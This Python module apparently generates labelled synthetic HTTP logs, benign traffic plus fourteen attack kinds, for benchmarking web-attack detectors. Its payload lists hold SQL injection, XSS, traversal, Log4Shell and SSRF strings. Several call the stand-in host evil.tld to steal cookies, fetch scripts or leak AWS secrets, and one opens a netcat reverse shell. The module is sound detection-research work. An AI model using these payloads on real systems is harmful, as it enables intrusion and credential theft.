"""Session-based synthetic HTTP traffic generator (benign + 12 attack families).

Design choices that keep the benchmark honest:
* Benign and attack sessions draw timestamps from the *same* diurnal sampler, so
  hour/day features carry no label signal.
* Benign traffic contains hard negatives: search terms such as "select", "union",
  "drop", "O'Reilly", tracking tokens, unicode %-encoding, 404s, bots and curl health checks.
* Attacks include stealthy variants (browser UA, low rate, case/comment/encoding obfuscation),
  so models cannot win on the user-agent or rate alone.
* Each session belongs to one source IP; the train/test split is grouped by IP.
"""
from __future__ import annotations

import random
import string
from dataclasses import dataclass
from datetime import datetime, timedelta, timezone
from urllib.parse import quote

from app.engines.web.log_parser import HttpRequest, split_uri

BROWSER_UA = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 15; Pixel 9) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36 Edg/130.0.0.0",
]
BENIGN_BOT_UA = [
    "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
    "Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)",
    "curl/8.5.0", "kube-probe/1.31", "Prometheus/2.54.1", "python-requests/2.32.3",
]
SCANNER_UA = ["sqlmap/1.8.11#stable (https://sqlmap.org)", "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000562)",
              "Nuclei - Open-source project (github.com/projectdiscovery/nuclei)", "gobuster/3.6", "Fuzz Faster U Fool v2.1.0",
              "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)", "masscan/1.3", "WPScan v3.8.27"]
WORDS = ["laptop", "red shoes", "coffee mug", "python book", "select a size", "union jack flag", "drop shipping",
         "O'Reilly media", "rock & roll", "C++ primer", "100% cotton", "best <3 gifts", "where from", "update firmware",
         "café table", "naïve bayes", "script writing tips", "alert clock", "order by price", "1=1 puzzle"]
PRODUCTS = ["shoes", "laptops", "phones", "books", "kitchen", "garden", "toys", "audio"]


def _token(n: int) -> str:
    return "".join(random.choices(string.ascii_letters + string.digits + "-_", k=n))


def benign_uri() -> tuple[str, str]:
    r = random.random()
    if r < 0.18:
        return "GET", random.choice(["/", "/index.html", "/about", "/contact", "/faq", "/pricing"])
    if r < 0.38:
        ext = random.choice(["js", "css", "png", "jpg", "svg", "woff2", "webp"])
        return "GET", f"/static/{random.choice(['js','css','img','fonts'])}/{_token(8).lower()}.{random.choice(['min.',''])}{ext}"
    if r < 0.52:
        return "GET", f"/products/{random.choice(PRODUCTS)}/{random.randint(1, 99999)}"
    if r < 0.62:
        q = quote(random.choice(WORDS), safe="")
        extra = random.choice(["", f"&page={random.randint(1,20)}", "&sort=price_asc", f"&utm_source=newsletter&utm_campaign={_token(10)}"])
        return "GET", f"/search?q={q}{extra}"
    if r < 0.72:
        return "GET", f"/api/v1/items?page={random.randint(1,50)}&limit={random.choice([10,20,50])}&category={random.choice(PRODUCTS)}"
    if r < 0.78:
        return "POST", random.choice(["/api/v1/cart", "/api/v1/events", "/login", "/api/v1/checkout", "/graphql"])
    if r < 0.84:
        return "GET", f"/blog/{random.randint(2019,2026)}/{random.randint(1,12):02d}/{'-'.join(random.sample(WORDS[:12], 2)).replace(' ', '-')}"
    if r < 0.89:
        return "GET", f"/auth/callback?code={_token(32)}&state={_token(16)}"
    if r < 0.93:
        return "GET", f"/track?id={_token(24)}&ref={quote('https://www.google.com/', safe='')}"
    if r < 0.96:
        return "GET", random.choice(["/favicon.ico", "/robots.txt", "/sitemap.xml", "/manifest.json", "/healthz"])
    return "GET", f"/{random.choice(['old-page', 'promo2023', 'missing', 'img/banner.gif', 'wp-content/uploads/2020/a.jpg'])}"


def benign_status(method: str, uri: str) -> int:
    if uri.startswith("/static/") and random.random() < 0.3:
        return 304
    if any(x in uri for x in ("old-page", "promo2023", "missing", "banner.gif", "wp-content")):
        return 404
    if uri == "/login" and random.random() < 0.25:
        return 401
    r = random.random()
    return 200 if r < 0.93 else random.choice([301, 302, 404, 500, 204])


# ---------------------------------------------------------------- attack payloads
SQLI = ["' OR '1'='1", "1' OR 1=1-- -", "1 UNION SELECT username,password FROM users--", "1' AND SLEEP(5)#",
        "1;DROP TABLE users", "' UNION/**/SELECT/**/null,version()--", "1' AND extractvalue(1,concat(0x7e,database()))-- ",
        "admin'--", "1' oR '1'='1", "-1 UnIoN SeLeCt 1,2,group_concat(table_name) from information_schema.tables",
        "1)) OR benchmark(10000000,MD5(1))#", "1' waitfor delay '0:0:5'--", "' AND 1=CONVERT(int,@@version)--"]
XSS = ["<script>alert(1)</script>", "<img src=x onerror=alert(document.cookie)>", "\"><svg/onload=alert(1)>",
       "javascript:alert(1)", "<iframe src=javascript:alert(1)>", "<details open ontoggle=prompt(1)>",
       "'-alert(1)-'", "<body onload=alert('xss')>", "<ScRiPt>document.location='http://evil.tld/?c='+document.cookie</sCrIpT>"]
TRAVERSAL = ["../../../../etc/passwd", "..%2f..%2f..%2fetc%2fpasswd", "....//....//etc/passwd", "..\\..\\..\\windows\\win.ini",
             "%2e%2e/%2e%2e/%2e%2e/etc/shadow", "..%c0%af..%c0%afetc/passwd", "../../../../proc/self/environ"]
LFI = ["php://filter/convert.base64-encode/resource=index.php", "/etc/passwd%00", "http://evil.tld/shell.txt?",
       "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOyA/Pg==", "expect://id", "C:\\Windows\\win.ini"]
CMDI = [";cat /etc/passwd", "| id", "`whoami`", "$(uname -a)", "&& wget http://evil.tld/x.sh -O /tmp/x", "; nc -e /bin/sh 10.0.0.5 4444",
        "|| curl http://evil.tld/$(id)", ";${IFS}cat${IFS}/etc/passwd", "127.0.0.1; ping -c 3 evil.tld"]
LOG4J = ["${jndi:ldap://evil.tld:1389/a}", "${${lower:j}ndi:${lower:l}dap://x.evil.tld/b}", "${jndi:dns://evil.tld/c}",
         "${${::-j}${::-n}${::-d}${::-i}:rmi://evil.tld/d}", "${jndi:ldap://${env:AWS_SECRET_ACCESS_KEY}.evil.tld/e}"]
SSRF = ["http://169.254.169.254/latest/meta-data/iam/security-credentials/", "http://127.0.0.1:6379/", "gopher://127.0.0.1:25/_HELO",
        "http://localhost:8080/admin", "http://metadata.google.internal/computeMetadata/v1/", "file:///etc/passwd", "http://10.0.0.1/internal"]
CRLF = ["%0d%0aSet-Cookie:%20session=attacker", "%0d%0aLocation:%20http://evil.tld", "%0aX-Injected:%20yes"]
REDIRECT = ["https://evil-phish.tld/login", "//evil.tld", "%2f%2fevil.tld%2f", "https://paypa1-secure.com/verify"]
DOUBLE = ["%252e%252e%252fetc%252fpasswd", "%253Cscript%253Ealert(1)%253C/script%253E", "%2527%2520OR%25201=1"]
PROBES = ["/.env", "/.git/config", "/wp-login.php", "/wp-config.php.bak", "/phpmyadmin/index.php", "/admin/config.php",
          "/backup.sql", "/.aws/credentials", "/server-status", "/actuator/env", "/phpinfo.php", "/.DS_Store", "/config.json",
          "/api/swagger.json", "/cgi-bin/test.cgi", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "/.htpasswd",
          "/db.zip", "/console", "/solr/admin/info/system", "/owa/auth/logon.aspx", "/xmlrpc.php", "/shell.php", "/HNAP1/"]
PARAMS = ["id", "q", "search", "page", "file", "cat", "item", "user", "name", "lang", "view", "ref"]


def _enc(p: str) -> str:
    return quote(p, safe="") if random.random() < 0.6 else p.replace(" ", "+")


def attack_request(kind: str) -> tuple[str, str, str, int]:
    """Return (method, uri, body, status)."""
    prm = random.choice(PARAMS)
    base = random.choice(["/search", "/products", "/api/v1/items", "/index.php", "/view", "/page"])
    if kind == "sqli":
        return random.choice(["GET", "GET", "POST"]), f"{base}?{prm}={_enc(random.choice(SQLI))}", "", random.choice([200, 200, 500, 403])
    if kind == "xss":
        return "GET", f"{base}?{prm}={_enc(random.choice(XSS))}", "", random.choice([200, 200, 403])
    if kind == "traversal":
        return "GET", random.choice([f"/download?file={random.choice(TRAVERSAL)}", f"/static/{random.choice(TRAVERSAL)}",
                                     f"/image?path={_enc(random.choice(TRAVERSAL))}"]), "", random.choice([400, 404, 200, 403])
    if kind == "lfi":
        return "GET", f"/index.php?page={_enc(random.choice(LFI))}", "", random.choice([200, 500, 404])
    if kind == "cmdi":
        return random.choice(["GET", "POST"]), f"/api/ping?host={_enc('127.0.0.1' + random.choice(CMDI))}", "", random.choice([200, 500])
    if kind == "log4shell":
        return "GET", random.choice([f"/?x={_enc(random.choice(LOG4J))}", f"/api/login?user={_enc(random.choice(LOG4J))}",
                                     f"/{_enc(random.choice(LOG4J))}"]), "", random.choice([200, 400, 404])
    if kind == "ssrf":
        return "GET", f"/fetch?{random.choice(['url', 'uri', 'dest', 'callback', 'feed'])}={_enc(random.choice(SSRF))}", "", random.choice([200, 500, 400])
    if kind == "crlf":
        return "GET", f"/redirect?to=/home{random.choice(CRLF)}", "", random.choice([302, 400])
    if kind == "redirect":
        return "GET", f"/login?{random.choice(['next', 'redirect', 'returnUrl', 'goto'])}={random.choice(REDIRECT)}", "", 302
    if kind == "double":
        return "GET", f"/files/{random.choice(DOUBLE)}", "", random.choice([400, 404])
    if kind == "xxe":
        body = '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>'
        return "POST", random.choice(["/api/v1/import", "/xmlrpc", "/soap"]) + f"?xml={_enc(body)}", body, random.choice([200, 500])
    if kind == "scanner":
        return "GET", random.choice(PROBES), "", random.choice([404, 404, 404, 403, 200, 301])
    if kind == "bruteforce":
        return "POST", random.choice(["/login", "/wp-login.php", "/api/v1/auth/token", "/admin/login"]), \
            f"user=admin&pass={_token(8)}", random.choice([401, 401, 401, 403, 200])
    if kind == "flood":
        m, u = benign_uri()
        return m, u, "", random.choice([200, 200, 200, 503, 429])
    raise ValueError(kind)


ATTACK_KINDS = ["sqli", "xss", "traversal", "lfi", "cmdi", "log4shell", "ssrf", "crlf", "redirect", "double", "xxe",
                "scanner", "bruteforce", "flood"]
SESSION_SHAPE = {   # (min_len, max_len, mean inter-arrival seconds)
    "flood": (60, 200, 0.12), "scanner": (30, 160, 0.3), "bruteforce": (25, 120, 0.6),
}


@dataclass
class LabeledRequest:
    req: HttpRequest
    label: int
    kind: str


def _public_ip() -> str:
    while True:
        a = random.randint(1, 223)
        if a not in (10, 127, 169, 172, 192):
            return f"{a}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"


def _session_start(t0: datetime) -> datetime:
    day = random.randint(0, 6)
    hour = random.choices(range(24), weights=[2, 1, 1, 1, 1, 2, 3, 5, 7, 8, 8, 8, 8, 8, 8, 8, 8, 7, 7, 6, 5, 4, 3, 2])[0]
    return t0 + timedelta(days=day, hours=hour, minutes=random.randint(0, 59), seconds=random.randint(0, 59))


def generate(n_benign_sessions: int = 2200, n_attack_sessions: int = 700, seed: int = 42,
             t0: datetime | None = None) -> list[LabeledRequest]:
    random.seed(seed)
    t0 = t0 or datetime(2026, 11, 2, tzinfo=timezone.utc)
    out: list[LabeledRequest] = []
    for _ in range(n_benign_sessions):
        ip = _public_ip() if random.random() > 0.15 else f"10.{random.randint(0,20)}.{random.randint(0,255)}.{random.randint(2,254)}"
        bot = random.random() < 0.12
        ua = random.choice(BENIGN_BOT_UA if bot else BROWSER_UA)
        t = _session_start(t0)
        n = random.randint(3, 60) if not bot else random.randint(5, 120)
        mean_gap = random.uniform(0.4, 15.0) if not bot else random.uniform(0.5, 4.0)
        ref = "" if bot else random.choice(["", "https://www.google.com/", "https://example-shop.local/"])
        for _ in range(n):
            m, uri = benign_uri()
            out.append(LabeledRequest(_mk(ip, t, m, uri, benign_status(m, uri), ua, ref, ""), 0, "benign"))
            t += timedelta(seconds=random.expovariate(1 / mean_gap))
    for _ in range(n_attack_sessions):
        kind = random.choice(ATTACK_KINDS)
        ip = _public_ip()
        stealthy = random.random() < 0.45
        if kind == "scanner" or (not stealthy and random.random() < 0.6):
            ua = random.choice(SCANNER_UA)
        elif random.random() < 0.15:
            ua = random.choice(["curl/8.5.0", "python-requests/2.32.3", "Go-http-client/1.1", ""])
        else:
            ua = random.choice(BROWSER_UA)
        lo, hi, gap = SESSION_SHAPE.get(kind, (4, 40, 2.5))
        if stealthy and kind not in ("flood",):
            gap *= random.uniform(3, 12)
            hi = max(lo + 1, hi // 3)
        t = _session_start(t0)
        for _ in range(random.randint(lo, hi)):
            m, uri, body, st = attack_request(kind)
            out.append(LabeledRequest(_mk(ip, t, m, uri, st, ua, "", body), 1, kind))
            t += timedelta(seconds=random.expovariate(1 / gap))
    out.sort(key=lambda r: r.req.timestamp)
    return out


def _mk(ip, t, method, uri, status, ua, ref, body) -> HttpRequest:
    path, query = split_uri(uri)
    size = 0 if status in (204, 304) else int(random.lognormvariate(8.0, 1.3)) if status < 400 else random.randint(150, 600)
    return HttpRequest(source_ip=ip, timestamp=t, method=method, path=path, query=query, protocol="HTTP/1.1",
                       status=status, response_size=size, referer=ref, user_agent=ua, body=body)
